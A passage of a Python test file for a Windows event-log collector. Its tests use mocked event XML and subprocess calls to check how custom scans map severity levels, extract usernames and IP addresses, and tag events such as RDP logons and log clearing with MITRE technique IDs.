    assert "timediff(@SystemTime) <= 86400000" in q_arg

    body = res.json()
    assert body["custom_scan"] is True
    assert body["custom_event_ids"] == [4720, 4732]
    assert body["custom_channel"] == "Security"
    assert body["total_events"] == 1
    assert body["events"][0]["event_id"] == 4720
    assert body["events"][0]["severity"] == "High"
    assert body["events"][0]["mitre_techniques"] == ["T1136.001"]
    assert isinstance(body["session_and_boot_summary"], dict)


def test_custom_scan_hybrid_xml_parsing_qualifiers_levels_known_enrichers_and_missing_channels(monkeypatch):
    import subprocess as _sp

    xml_7036_qualifiers = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><Provider Name='Service Control Manager'/>"
        "<EventID Qualifiers='16384'>7036</EventID><Level>4</Level>"
        "<TimeCreated SystemTime='2026-11-26T09:00:00.123Z'/>"
        "<Channel>System</Channel></System>"
        "<EventData><Data Name='param1'>Windows Defender</Data><Data Name='param2'>running</Data></EventData>"
        "</Event>"
    )
    xml_level1 = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><Provider Name='CustomCritApp'/><EventID>9001</EventID><Level>1</Level>"
        "<TimeCreated SystemTime='2026-11-26T09:05:00.000Z'/><Channel>Application</Channel></System>"
        "<EventData><Data Name='TargetUserName'>Alice</Data><Data Name='IpAddress'>10.20.30.40</Data></EventData>"
        "</Event>"
    )
    xml_level2 = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><Provider Name='CustomErrApp'/><EventID>9002</EventID><Level>2</Level>"
        "<TimeCreated SystemTime='2026-11-26T09:04:00.000Z'/><Channel>Application</Channel></System>"
        "<EventData><Data Name='AccountName'>Bob</Data></EventData>"
        "</Event>"
    )
    xml_level3 = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><Provider Name='CustomWarnApp'/><EventID>9003</EventID><Level>3</Level>"
        "<TimeCreated SystemTime='2026-11-26T09:03:00.000Z'/><Channel>Application</Channel></System>"
        "<EventData><Data Name='Info'>Warning detail</Data></EventData>"
        "</Event>"
    )
    xml_known_4624 = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><Provider Name='Microsoft-Windows-Security-Auditing'/>"
        "<EventID>4624</EventID><Level>0</Level>"
        "<TimeCreated SystemTime='2026-11-26T09:10:00.000Z'/><Channel>Security</Channel></System>"
        "<EventData>"
        "<Data Name='TargetUserName'>AdminOps</Data>"
        "<Data Name='TargetDomainName'>CORP</Data>"
        "<Data Name='LogonType'>10</Data>"
        "<Data Name='IpAddress'>45.33.32.156</Data>"
        "</EventData></Event>"
    )
    xml_known_1102 = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><Provider Name='Microsoft-Windows-Eventlog'/>"
        "<EventID>1102</EventID><Level>4</Level>"
        "<TimeCreated SystemTime='2026-11-26T09:12:00.000Z'/><Channel>Security</Channel></System>"
        "<EventData><Data Name='SubjectUserName'>Intruder</Data><Data Name='SubjectDomainName'>HOST</Data></EventData>"
        "</Event>"
    )

    def fake_subprocess_run(cmd, **kwargs):
        chan = cmd[2]
        if chan == "System":
            return _sp.CompletedProcess(cmd, 0, stdout=xml_7036_qualifiers, stderr="")
        if chan == "Application":
            return _sp.CompletedProcess(cmd, 0, stdout=xml_level1 + "\n" + xml_level2 + "\n" + xml_level3, stderr="")
        if chan == "Security":
            return _sp.CompletedProcess(cmd, 0, stdout=xml_known_4624 + "\n" + xml_known_1102, stderr="")
        if chan == "Microsoft-Windows-Sysmon/Operational":
            # Simulate Sysmon not installed
            return _sp.CompletedProcess(cmd, 15007, stdout="", stderr="The specified channel could not be found.")
        return _sp.CompletedProcess(cmd, 0, stdout="", stderr="")

    monkeypatch.setattr(event_logs.subprocess, "run", fake_subprocess_run)

    res = event_logs.collect_custom_event_logs(
        hours=24,
        event_ids=[7036, 9001, 9002, 9003, 4624, 1102],
        channel="all",
    )
    assert res["custom_scan"] is True
    assert res["security_log_restricted"] is False
    by_id = {e["event_id"]: e for e in res["events"]}

    # Qualifiers attribute on <EventID> & Level 4 -> Info
    assert 7036 in by_id
    assert by_id[7036]["severity"] == "Info"
    assert by_id[7036]["category"] == "Custom Event"
    assert by_id[7036]["mitre_techniques"] == []
    assert by_id[7036]["timestamp"] == "2026-11-26 09:00:00"
    assert "Service Control Manager / EventID 7036" in by_id[7036]["summary"]

    # Level mapping 1->Critical, 2->High, 3->Medium + TargetUserName & IpAddress extraction
    assert by_id[9001]["severity"] == "Critical"
    assert by_id[9001]["username"] == "Alice"
    assert by_id[9001]["source_ip"] == "10.20.30.40"
    assert by_id[9001]["mitre_techniques"] == []
    assert by_id[9002]["severity"] == "High"
    assert by_id[9002]["username"] == "Bob"
    assert by_id[9003]["severity"] == "Medium"

    # Known enrichers preserved (4624 & 1102)
    assert by_id[4624]["category"] == "RDP Logon"
    assert by_id[4624]["severity"] == "High"
    assert by_id[4624]["access_mode"] == "remote"
    assert by_id[4624]["mitre_techniques"] == ["T1021.001"]
    assert by_id[1102]["category"] == "Log Cleared"
    assert by_id[1102]["severity"] == "Critical"
    assert by_id[1102]["mitre_techniques"] == ["T1070.001"]


def test_empty_event_ids_runs_default_scan_unchanged(monkeypatch):
    def fake_fetch(hours: int) -> Dict[str, Any]:
        return {
            "system": [
                {"timestamp": "2026-11-26 10:00:00", "event_id": 7045, "service_name": "SvcA", "image_path": r"C:\a.exe"}
            ],
            "security": [],
            "security_restricted": False,
            "powershell": [],
        }

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fake_fetch)

    for qs in ("hours=24", "hours=24&event_ids=", "hours=24&event_ids=%20%20%20"):
        res = client.get(f"/api/v1/event-logs?{qs}")
        assert res.status_code == 200
        body = res.json()
        assert body["custom_scan"] is False
        assert body["new_service_count"] == 1
        assert body["total_events"] == 1
